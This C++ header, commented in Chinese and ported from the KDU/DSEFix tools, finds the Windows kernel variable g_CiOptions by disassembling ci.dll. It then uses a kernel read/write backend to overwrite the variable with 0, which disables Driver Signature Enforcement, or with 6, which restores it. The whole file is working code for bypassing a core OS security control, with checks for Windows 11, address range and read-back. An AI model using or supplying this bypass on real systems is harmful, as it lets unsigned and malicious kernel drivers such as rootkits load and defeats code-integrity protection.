// DsePatch.h - DSE 开关（ci.dll!g_CiOptions 定位 + 写 0/6）
// 技术来源：hfiref0x/KDU dsefix.cpp（基于 DSEFix v1.3 的现代移植）
// 原理：CiInitialize 是 ci.dll 的导出函数；反汇编它找到 CipInitialize 的 call，
//       再反汇编 CipInitialize 找到第一条 `mov [rip+disp32], r32`，其目标即 g_CiOptions。
// 注意：Win11 起 ci.dll 的 CiPolicy 节被写保护，写会直接 bugcheck；本机为 Win10，无此问题。
#pragma once

#include "../common.h"
#include "KernelRw.h"
#include "hde/hde64.h"

namespace receipt {

// ============ 指令形态判断（KDU 移植） ============
namespace dse_internal {

    inline bool HasRexPrefix(const hde64s* hs, const uint8_t* code, uint8_t rexMask, uint8_t rexValue) {
        if (hs == nullptr || code == nullptr) return false;
        if (hs->len != 3) return false;
        uint8_t rex = code[0];
        if ((rex & 0xF0) != 0x40) return false;
        if ((rex & rexMask) != rexValue) return false;
        return true;
    }

    // mov [rsp+disp8], rax  (48 89 44 24 xx)  或  mov [rsp+disp32], rax (48 89 84 24 xx xx xx xx)
    inline bool IsRspStoreRax(const hde64s* hs, const uint8_t* code) {
        if (hs == nullptr || code == nullptr) return false;
        if (code[0] != 0x48) return false;
        if (hs->opcode != 0x89) return false;
        if (!(hs->flags & F_MODRM)) return false;
        uint8_t modrm = hs->modrm;
        if (hs->len == 5) {
            if ((modrm == 0x44) && (code[3] == 0x24)) return true;
        }
        if (hs->len == 8) {
            if ((modrm == 0x84) && (code[3] == 0x24)) return true;
        }
        return false;
    }

    // mov [rip+disp32], r32  （opcode 0x89，mod=00 rm=101，disp32，非 64 位 store）
    inline bool IsRipRelativeStore32(const hde64s* hs, const uint8_t* code) {
        if (hs == nullptr || code == nullptr) return false;
        if (hs->opcode != 0x89) return false;
        if (!(hs->flags & F_MODRM)) return false;
        if (!(hs->flags & F_DISP32)) return false;
        if ((hs->len > 1) && (code[0] == 0x48)) return false;  // 跳过 64 位 store
        uint8_t mod = (hs->modrm >> 6) & 0x3;
        uint8_t rm = hs->modrm & 0x7;
        if (mod != 0 || rm != 5) return false;
        return true;
    }

    // 寄存器间 mov（opcode 0x8B），带 ModRM 与 REX 约束
    inline bool IsRegToRegMov(const hde64s* hs, const uint8_t* code, uint8_t modRm, uint8_t rexMask, uint8_t rexValue) {
        if (hs == nullptr || code == nullptr) return false;
        if (hs->opcode != 0x8B) return false;
        if (!(hs->flags & F_MODRM)) return false;
        if (hs->modrm != modRm) return false;
        if (hs->len == 2) return ((rexMask == 0) && (rexValue == 0));
        if (hs->len != 3) return false;
        return HasRexPrefix(hs, code, rexMask, rexValue);
    }

    // 校验 CiInitialize 中调用 CipInitialize 前的参数装载序列，返回 call 指令的偏移（0=未找到）
    inline uint32_t ValidateCiInitializeCode(const uint8_t* code, uint32_t offset, uint32_t maxLen) {
        if (code == nullptr || maxLen < 16) return 0;
        if (offset >= maxLen) return 0;

        hde64s hs;

        // 1) mov r9, rbx (4C 8B CB)
        if ((offset + 3) > maxLen) return 0;
        memset(&hs, 0, sizeof(hs));
        hde64_disasm(&code[offset], &hs);
        if (hs.flags & F_ERROR) return 0;
        if (!IsRegToRegMov(&hs, &code[offset], 0xCB, 0x0C, 0x0C)) return 0;
        offset += hs.len;

        // 2) mov r8, rdi (4C 8B C7) 或 mov r8d, edi (44 8B C7)
        if ((offset + 3) > maxLen) return 0;
        memset(&hs, 0, sizeof(hs));
        hde64_disasm(&code[offset], &hs);
        if (hs.flags & F_ERROR) return 0;
        if (!(IsRegToRegMov(&hs, &code[offset], 0xC7, 0x0C, 0x0C) ||
              IsRegToRegMov(&hs, &code[offset], 0xC7, 0x04, 0x04))) return 0;
        offset += hs.len;

        // 3) mov rdx, rsi (48 8B D6) 或 (mov [rsp+..], rax + mov rdx, rsi)
        if ((offset + 3) > maxLen) return 0;
        memset(&hs, 0, sizeof(hs));
        hde64_disasm(&code[offset], &hs);
        if (hs.flags & F_ERROR) return 0;
        if (IsRegToRegMov(&hs, &code[offset], 0xD6, 0x08, 0x08)) {
            offset += hs.len;
        } else if (IsRspStoreRax(&hs, &code[offset])) {
            offset += hs.len;
            if ((offset + 3) > maxLen) return 0;
            memset(&hs, 0, sizeof(hs));
            hde64_disasm(&code[offset], &hs);
            if (hs.flags & F_ERROR) return 0;
            if (!IsRegToRegMov(&hs, &code[offset], 0xD6, 0x08, 0x08)) return 0;
            offset += hs.len;
        } else {
            return 0;
        }

        // 4) mov ecx, ebp (8B CD) len=2
        if ((offset + 2) > maxLen) return 0;
        memset(&hs, 0, sizeof(hs));
        hde64_disasm(&code[offset], &hs);
        if (hs.flags & F_ERROR) return 0;
        if (hs.len != 2) return 0;
        if (!(hs.flags & F_MODRM)) return 0;
        if (hs.opcode != 0x8B) return 0;
        if (hs.modrm != 0xCD) return 0;
        offset += hs.len;

        return offset;
    }

} // namespace dse_internal

// ============ DSE 补丁 ============
class DsePatch {
public:
    // 枚举内核模块（NtQuerySystemInformation SystemModuleInformation=11）。
    // 命中 baseNameSubstr（大小写不敏感）时返回 ImageBase，并通过 outSize 回传 ImageSize。
    static uint64_t FindModuleBase(const char* baseNameSubstr, uint64_t* outSize = nullptr) {
        if (outSize) *outSize = 0;
        using NtQuerySystemInformationFn = NTSTATUS(NTAPI*)(int, PVOID, ULONG, PULONG);
        auto ntQuery = reinterpret_cast<NtQuerySystemInformationFn>(Resolve(L"ntdll.dll", "NtQuerySystemInformation"));
        if (!ntQuery) return 0;

        ULONG needed = 0;
        ntQuery(11, nullptr, 0, &needed);
        if (needed == 0) return 0;

        std::vector<uint8_t> buf(needed);
        if (ntQuery(11, buf.data(), needed, &needed) != 0) return 0;

        // RTL_PROCESS_MODULE_INFORMATION: ImageBase@0x10, ImageSize@0x18, FullPathName@0x28
        uint32_t count = *reinterpret_cast<uint32_t*>(buf.data());
        size_t nameSubLen = strlen(baseNameSubstr);
        for (uint32_t i = 0; i < count; i++) {
            size_t off = 8 + static_cast<size_t>(i) * 296;
            if (off + 0x28 + 256 > buf.size()) break;
            uint64_t imageBase = *reinterpret_cast<uint64_t*>(buf.data() + off + 0x10);
            uint32_t imageSize = *reinterpret_cast<uint32_t*>(buf.data() + off + 0x18);
            const char* path = reinterpret_cast<const char*>(buf.data() + off + 0x28);
            std::string name(path);
            size_t slash = name.find_last_of("\\/");
            std::string base = (slash == std::string::npos) ? name : name.substr(slash + 1);
            if (_strnicmp(base.c_str(), baseNameSubstr, nameSubLen) == 0) {
                if (outSize) *outSize = imageSize;
                return imageBase;
            }
        }
        return 0;
    }

    // 获取 NT 构建号（RtlGetVersion，标准 RTL_OSVERSIONINFOW 结构）
    static uint32_t NtBuildNumber() {
        using RtlGetVersionFn = NTSTATUS(NTAPI*)(PVOID);
        auto rtl = reinterpret_cast<RtlGetVersionFn>(Resolve(L"ntdll.dll", "RtlGetVersion"));
        if (!rtl) return 0;

        struct OSVERSIONINFOW_X { uint32_t size; uint32_t major; uint32_t minor; uint32_t build; uint32_t platform; wchar_t csd[128]; };
        OSVERSIONINFOW_X ovi{};
        ovi.size = sizeof(ovi);
        if (rtl(&ovi) != 0) return 0;
        return ovi.build;
    }

    // 定位 ci.dll!g_CiOptions 内核地址（返回 0=失败）
    static uint64_t FindCiOptions(uint64_t ciKernelBase, uint32_t buildNumber) {
        // 1) 用户态映射 ci.dll（不解析导入、不执行初始化），用于模式搜索
        wchar_t sysDir[MAX_PATH] = {0};
        if (!GetSystemDirectoryW(sysDir, MAX_PATH)) return 0;
        std::wstring ciPath = std::wstring(sysDir) + L"\\ci.dll";

        HMODULE mapped = LoadLibraryExW(ciPath.c_str(), nullptr, DONT_RESOLVE_DLL_REFERENCES);
        if (!mapped) return 0;

        uint64_t result = 0;
        do {
            auto ciInit = reinterpret_cast<uint8_t*>(GetProcAddress(mapped, "CiInitialize"));
            if (!ciInit) break;

            hde64s hs;
            uint8_t* ptrCode = ciInit;
            uint32_t offset = 0;
            LONG relativeValue = 0;
            bool found = false;

            const uint32_t RS3 = 16299;  // NT_WIN10_REDSTONE3

            if (buildNumber < RS3) {
                // Win8/8.1 ~ Win10 < RS3：找 jmp E9 转发
                do {
                    memset(&hs, 0, sizeof(hs));
                    hde64_disasm(&ptrCode[offset], &hs);
                    if (hs.flags & F_ERROR) break;
                    if (hs.len == 0) break;
                    if (hs.opcode == 0xE9 && hs.len == 5) {
                        relativeValue = *reinterpret_cast<LONG*>(ptrCode + offset + 1);
                        found = true;
                        break;
                    }
                    offset += hs.len;
                } while (offset < 256);
            } else {
                // Win10 RS3+：校验 CipInitialize 参数装载序列后找 call E8
                do {
                    memset(&hs, 0, sizeof(hs));
                    hde64_disasm(&ptrCode[offset], &hs);
                    if (hs.flags & F_ERROR) break;
                    if (hs.len == 0) break;
                    if (hs.len == 3) {
                        uint32_t k = dse_internal::ValidateCiInitializeCode(ptrCode, offset, 256);
                        if (k != 0) {
                            memset(&hs, 0, sizeof(hs));
                            hde64_disasm(&ptrCode[k], &hs);
                            if (hs.flags & F_ERROR) break;
                            if (hs.len == 0) break;
                            if (hs.opcode == 0xE8 && hs.len == 5) {
                                offset = k;
                                relativeValue = *reinterpret_cast<LONG*>(ptrCode + k + 1);
                                found = true;
                                break;
                            }
                        }
                    }
                    offset += hs.len;
                } while (offset < 256);
            }

            if (!found) break;

            // 跳转到 CipInitialize（或转发后的真实 CiInitialize）
            ptrCode = ptrCode + offset + hs.len + relativeValue;
            relativeValue = 0;
            offset = 0;
            found = false;

            // 在目标函数里找第一条 mov [rip+disp32], r32 → g_CiOptions
            do {
                memset(&hs, 0, sizeof(hs));
                hde64_disasm(&ptrCode[offset], &hs);
                if (hs.flags & F_ERROR) break;
                if (hs.len == 0) break;
                if (dse_internal::IsRipRelativeStore32(&hs, &ptrCode[offset])) {
                    relativeValue = static_cast<LONG>(hs.disp.disp32);
                    found = true;
                    break;
                }
                offset += hs.len;
            } while (offset < 256);

            if (!found) break;

            uint8_t* gCiOptionsUser = ptrCode + offset + hs.len + relativeValue;
            result = ciKernelBase + (gCiOptionsUser - reinterpret_cast<uint8_t*>(mapped));
        } while (false);

        FreeLibrary(mapped);
        return result;
    }

    // 写 DSE 状态：value=0 禁用（等价 no integrity checks），value=6 恢复默认。
    // 返回 0=成功；其他为失败码。outAddress 可选回传 g_CiOptions 内核地址。
    // 失败码：1=后端未就绪，2=定位 ci.dll 失败，3=定位 g_CiOptions 失败，
    //         4=地址越界（模式匹配误命中，安全熔断），5=写入/校验失败。
    static int SetDse(IKernelRw* rw, uint32_t value, uint64_t* outAddress) {
        if (outAddress) *outAddress = 0;
        if (!rw || !rw->isLoaded()) return 1;

        uint32_t build = NtBuildNumber();
        // Win11（build>=22000）起 ci.dll 的 CiPolicy 节被写保护，写 g_CiOptions 会直接 bugcheck。
        if (build >= 22000) return 6;  // 拒绝执行，防蓝屏

        uint64_t ciSize = 0;
        uint64_t ciBase = FindModuleBase("ci.dll", &ciSize);
        if (ciBase == 0) return 2;

        // MZ 头校验（用内核读，防止枚举到脏数据）
        {
            uint8_t mz[2] = {0};
            if (!rw->readMemory(ciBase, mz, 2) || mz[0] != 'M' || mz[1] != 'Z') return 2;
        }

        uint64_t gCiOptions = FindCiOptions(ciBase, build);
        if (gCiOptions == 0) return 3;

        // 范围校验：解析出的 g_CiOptions 必须落在 ci.dll 映像内，否则视为误命中熔断
        if (ciSize != 0 && (gCiOptions < ciBase || gCiOptions + sizeof(value) > ciBase + ciSize)) return 4;

        // 写入（g_CiOptions 是 4 字节）
        if (!rw->writeMemory(gCiOptions, &value, sizeof(value))) return 5;

        // 读回校验
        uint32_t verify = 0;
        if (!rw->readMemory(gCiOptions, &verify, sizeof(verify))) return 5;
        if (verify != value) return 5;

        if (outAddress) *outAddress = gCiOptions;
        return 0;
    }
};

} // namespace receipt
